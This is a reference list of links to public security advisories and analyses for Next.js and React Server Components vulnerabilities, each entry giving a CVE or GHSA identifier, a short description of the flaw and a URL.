- JFrog analysis, CVE-2025-29927 affected/fixed ranges — https://jfrog.com/blog/cve-2025-29927-next-js-authorization-bypass/
- Red Hat Bugzilla, CVE-2025-30218 (x-middleware-subrequest-id leak) — https://bugzilla.redhat.com/show_bug.cgi?id=2357034
- Vercel changelog, summary of CVE-2025-55182 (Next.js fixed lines) — https://vercel.com/changelog/cve-2025-55182
- react.dev advisory, React Server Components RCE (CVE-2025-55182) — https://react.dev/
- JFrog, CVE-2025-55182 / CVE-2025-66478 "React2Shell" — https://research.jfrog.com/post/react2shell/
- Rapid7, React2Shell technical write-up — https://rapid7.com/blog/post/etr-react2shell-cve-2025-55182-critical-unauthenticated-rce-affecting-react-server-components
- react.dev, "DoS and Source Code Exposure in React Server Components" (CVE-2025-55183 / -55184 / -67779, 2025-12-11) — https://react.dev/blog/2025/12/11/denial-of-service-and-source-code-exposure-in-react-server-components
- nextjs.org security update 2025-12-11 — https://nextjs.org/blog/security-update-2025-12-11
- nextjs.org September 2026 security release (CVE-2026-94483) — https://nextjs.org/blog/september-2026-security-release
- GHSA-cjq9-62q9-8jv4 / CVE-2026-94483 (image optimizer SSRF / DNS rebind) — https://osv.dev/vulnerability/CVE-2026-94483
- GHSA-fr5h-rqp8-mj6g / CVE-2024-34351 (Server Action Host-header SSRF) — https://github.com/vercel/next.js/security/advisories/GHSA-fr5h-rqp8-mj6g
- GHSA-gp8f-8m3g-qvj9 / CVE-2024-46982 (Pages Router cache poisoning) — https://osv.dev/vulnerability/CVE-2024-46982
- Vercel changelog, CVE-2025-49826 (204 cache DoS) — https://vercel.com/changelog/cve-2025-49826
- NVD, CVE-2025-49005 (App Router RSC/HTML cache poisoning) — https://nvd.nist.gov/vuln/detail/CVE-2025-49005
- GHSA-4342-x723-ch2f / CVE-2025-57822 (middleware next() SSRF) — https://osv.dev/GHSA-4342-x723-ch2f
- GitLab advisory mirror, CVE-2025-57752 (image cache-key confusion) — https://advisories.gitlab.com/pkg/npm/next/CVE-2025-57752/
- GitLab advisory mirror, CVE-2025-55173 (image arbitrary download) — https://advisories.gitlab.com/pkg/npm/next/CVE-2025-55173/
- Netlify security update, multiple Next.js vulnerabilities (2025-08) — https://www.netlify.com/changelog/security-update-multiple-vulnerabilities-in-next-js-2025-08/
